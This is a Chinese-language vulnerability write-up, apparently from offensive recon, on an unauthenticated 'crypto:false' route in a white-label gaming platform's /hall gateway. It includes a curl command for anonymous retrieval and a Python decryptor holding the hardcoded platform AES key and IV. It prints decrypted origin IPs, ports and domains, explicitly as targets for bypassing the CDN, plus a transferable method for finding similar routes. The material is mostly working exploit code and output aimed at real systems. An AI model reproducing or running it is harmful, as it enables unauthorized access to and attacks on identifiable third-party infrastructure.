# WG-lobby 系白标盘 /hall 网关：crypto:false 免信封路由泄露登录线路配置与源站 IP

## 结论与边界
- **成立**：`GET /hall/gameApi/v1/hall/gameRule/saasStatic/loginUrl` 是 per-route 配成 `crypto:false` 的免信封路由，/hall 网关的鉴权/信封中间件对该路由不生效；匿名（无 token/Cookie/签名）只带 `siteCode` + `currency` 两个站点头即返回 200 与业务密文。
- **数据面**：响应是 base64+AES-128-CBC，但用的是**全平台固定静态密钥**，等于明文。解出 `env=public-api` 的登录线路配置：`lineCode`、5 条游戏线路域名（wgmds / wgbos / rycmp / podnm / vuprppwldvo 短随机子域）、CloudFront 分发域，以及**裸源站 IP**（含非常规端口）。
- **定级 low 的原因**：泄露的是配置与拓扑，不含账号/资金/凭据。真正价值是给「绕过 CDN 直打源站」提供靶点，以及把「crypto:false 免信封路由」当成通用筛洞模式。
- **不要误判**：同路径加 `/hall/api` 前缀恒 404（36B `{"error_msg":"404 Route Not Found"}`）——网关有多个前缀族，信封/鉴权策略按路由配置，不是按前缀统一。

## 前置条件
1. `/hall` 网关可达（直连源站 IP 或同池落地域）。
2. 本机有系统代理时必须 `--noproxy '*'` / `requests(trust_env=False)`，否则代理页会造出假 200。
3. 知道目标租户的 `siteCode` 与该租户启用的一种 `currency`（如 USDT/CNY/…）。无需账号、Cookie、token、设备态。

## 复现脚本（curl + python 解密）

```bash
# 1) 匿名拉密文（无任何凭据）
curl -sk --noproxy '*' --http1.1 \
  -H 'siteCode: 101' -H 'currency: USDT' \
  'https://<GW>/hall/gameApi/v1/hall/gameRule/saasStatic/loginUrl' \
  -o loginurl.b64 -w '\n[%{http_code} %{size_download}]\n'
# 期望：[200 2732]，无 X-Env-Go-Biz 响应头，仅 X-Env-Gateway:1
```

```python
#!/usr/bin/env python3
# usage: python3 saasstatic_loginurl_dec.py loginurl.b64
# 依赖: pip install pycryptodome
import base64, json, sys
from Crypto.Cipher import AES

KEY = b"46233ef7d5e864a0"      # 全平台固定 k1（ASCII 16B）
IV  = b"5421698523412578"      # 固定 IV（ASCII 16B）

def dec(b64):
    ct = base64.b64decode(b"".join(b64.split()))
    pt = AES.new(KEY, AES.MODE_CBC, IV).decrypt(ct)
    return pt.rstrip(b"\x00")   # ZeroPadding

if __name__ == "__main__":
    raw = open(sys.argv[1], "rb").read()
    pt = dec(raw)
    obj = json.loads(pt)
    print(json.dumps(obj, ensure_ascii=False, indent=2))
    # 关键字段：env / lineCode / 各线路域名 / cloudfront 域 / 裸 IP(:port)
```

## 实测回显（结构示例）
```
HTTP/1.1 200，Content-Length: 2732（base64）
→ decode: 2048B（128 个 AES 块整）
→ AES-128-CBC(46233ef7d5e864a0 / 5421698523412578) 解密：
{
  "env": "public-api",
  ...,
  "lineCode": 1031,
  "...": "5 条游戏线路域名（wgmds/wgbos/rycmp/podnm/vuprppwldvo）",
  "...": "d1bg3h75551782.cloudfront.net 等分发域",
  "...": "140.150.33.90 / 134.49.239.76 / 142.99.29.123:44305 / dianshang.lcuxya.cn"
}
```

## 判据（三条）
1. 匿名 GET `saasStatic/loginUrl` 返回 **200 且体积 >1KB**（不是错误 JSON）。
2. 响应**没有** `X-Env-Go-Biz` 信封头（有则说明走了正常加密路由，需按 chipher 信封处理）。
3. 固定 key 解出 JSON 且含 `env` + 线路域名/裸 IP。三条齐才算成立。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 拿到 HTML/代理页假 200 | 走了系统代理 → `--noproxy '*'` / `trust_env=False` |
| 解密乱码或 padding 异常 | 用了 `md5(token+md5(token))[2:18]` 派生 key；本路由是固定 key |
| 404 `{"error_msg":"404 Route Not Found"}` | 前缀错（打到 `/hall/api/...`），免信封路由在 `/hall/gameApi/...` |
| 200 但解出错误码 | `currency` 不是该 siteCode 启用的币种，换币种再试 |
| 需要 `x-data-mode: chipher` 才通 | 说明该路由不是 crypto:false，本条模式不适用 |

## 同类打法（可迁移）
在同一网关家族里，逐条对比「带 `/hall/api` 前缀 vs 免信封前缀」的响应头与体积，凡是无 `X-Env-Go-Biz`、体积明显偏大、GET 也能出的路由，都是 per-route `crypto:false` 候选。配置类静态接口（saasStatic / sysInfo / config）最容易漏配。